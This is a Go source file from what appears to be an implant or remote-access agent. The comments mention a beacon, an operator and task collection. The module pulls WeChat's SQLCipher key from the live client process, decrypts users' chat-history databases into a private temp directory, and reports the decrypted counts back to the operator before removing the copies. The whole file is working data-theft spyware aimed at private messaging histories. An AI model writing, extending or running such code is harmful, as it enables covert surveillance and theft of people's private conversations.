//go:build linux || windows || darwin

package main

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
)

// wechatDecrypted describes what the decrypt pass produced for one session.
type wechatDecrypted struct {
	// paths maps an original encrypted database path to its plaintext copy.
	paths map[string]string
	// dir is removed by cleanup.
	dir string
	// version is the live client build the key came from.
	version string
	// skipped lists databases the key did not open (a different key, or a
	// corrupt file); they are reported, never silently dropped.
	skipped []string
	// reason explains why no key was available at all.
	reason string
}

var (
	wechatKeyMu    sync.Mutex
	wechatKeyBytes []byte
	wechatKeyBuild string
)

// wechatLoadKey extracts the SQLCipher key and caches it for the process. Only a
// success is cached: "WeChat.exe is not running" is a transient state (the
// operator starts the client after the agent), and caching it would make every
// later collection report the stale reason until the beacon restarts.
func wechatLoadKey() ([]byte, string, error) {
	wechatKeyMu.Lock()
	defer wechatKeyMu.Unlock()
	if wechatKeyBytes != nil {
		return wechatKeyBytes, wechatKeyBuild, nil
	}
	key, version, err := wechatExtractKey() //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always errors; see the comparison below
	if err != nil {                         //nolint:staticcheck // dual-GOOS dispatch: the non-Windows stub always errors, so this comparison is statically dead there but live on Windows
		return nil, version, err
	}
	wechatKeyBytes = key
	wechatKeyBuild = version
	return key, version, nil
}

// wechatDecryptAll decrypts every encrypted database it can open with the live
// key, into one private temp dir.
//
// The unencrypted path is what the existing readers consume, so decryption stays
// a separate step: a database the key does not open keeps its "encrypted" report
// instead of turning into a query error, and no reader has to know about
// SQLCipher.
func wechatDecryptAll(encrypted []string) wechatDecrypted {
	result := wechatDecrypted{paths: make(map[string]string, len(encrypted))}
	if len(encrypted) == 0 {
		return result
	}
	key, version, err := wechatLoadKey()
	if err != nil {
		result.reason = err.Error()
		return result
	}
	result.version = version

	dir := weChatCacheDir()
	if err := os.MkdirAll(dir, 0o700); err != nil {
		result.reason = "cannot create the decryption cache: " + err.Error()
		return result
	}
	result.dir = dir

	for _, src := range encrypted {
		// Verify before writing anything: a wrong key produces a "successful"
		// decrypt whose pages are garbage, which SQLite then reports as a
		// corrupt database far from the real cause.
		if !weChatKeyVerifies(key, src) {
			result.skipped = append(result.skipped, filepath.Base(src))
			continue
		}
		name := wechatCacheName(src)
		dst := filepath.Join(dir, name)
		if err := weChatDecryptDatabase(key, src, dst); err != nil {
			result.skipped = append(result.skipped, filepath.Base(src))
			continue
		}
		result.paths[src] = dst
	}
	return result
}

// cleanup removes the plaintext copies. Called from the task handler's defer so
// chat history never outlives the collection of it.
func (d wechatDecrypted) cleanup() {
	if d.dir != "" {
		_ = os.RemoveAll(d.dir)
	}
}

// wechatEncryptedRemaining lists the databases that stayed encrypted: either the
// key did not verify them or decryption was unavailable altogether.
func wechatEncryptedRemaining(encrypted []string, d wechatDecrypted) []string {
	if len(encrypted) == 0 {
		return nil
	}
	if d.reason != "" {
		// No key: every encrypted shard stays unreadable.
		out := make([]string, 0, len(encrypted))
		for _, p := range encrypted {
			out = append(out, filepath.Base(p))
		}
		return out
	}
	out := make([]string, 0, len(d.skipped))
	out = append(out, d.skipped...)
	// A shard the key silently failed on (write error) is reported the same way.
	for _, p := range encrypted {
		if _, ok := d.paths[p]; !ok {
			base := filepath.Base(p)
			seen := false
			for _, s := range out {
				if s == base {
					seen = true
					break
				}
			}
			if !seen {
				out = append(out, base)
			}
		}
	}
	return out
}

// wechatDecryptReport renders the decryption state as comment lines the UI
// parses: the operator must be able to tell "decrypted N of M" from "no key".
func wechatDecryptReport(d wechatDecrypted, remaining []string, encryptedTotal int) string {
	var sb strings.Builder
	if encryptedTotal == 0 {
		return ""
	}
	if d.reason != "" {
		fmt.Fprintf(&sb, "# decrypt_error: %s\n", d.reason)
	} else {
		fmt.Fprintf(&sb, "# decrypted_dbs=%d of %d (WeChat %s)\n", len(d.paths), encryptedTotal, d.version)
	}
	if len(remaining) > 0 {
		fmt.Fprintf(&sb, "# encrypted_dbs=%d\n", len(remaining))
		fmt.Fprintf(&sb, "# encrypted: %s\n", strings.Join(remaining, "; "))
	}
	return sb.String()
}

// wechatCacheName builds a collision-free file name for a decrypted copy.
// WeChat reuses one file name (ChatMsg.db) in every account's Msg dir, so the
// account directory has to be part of the name.
func wechatCacheName(src string) string {
	dir := filepath.Dir(src)
	if strings.EqualFold(filepath.Base(dir), "Msg") {
		dir = filepath.Dir(dir)
	}
	account := filepath.Base(dir)
	return account + "_" + filepath.Base(src)
}
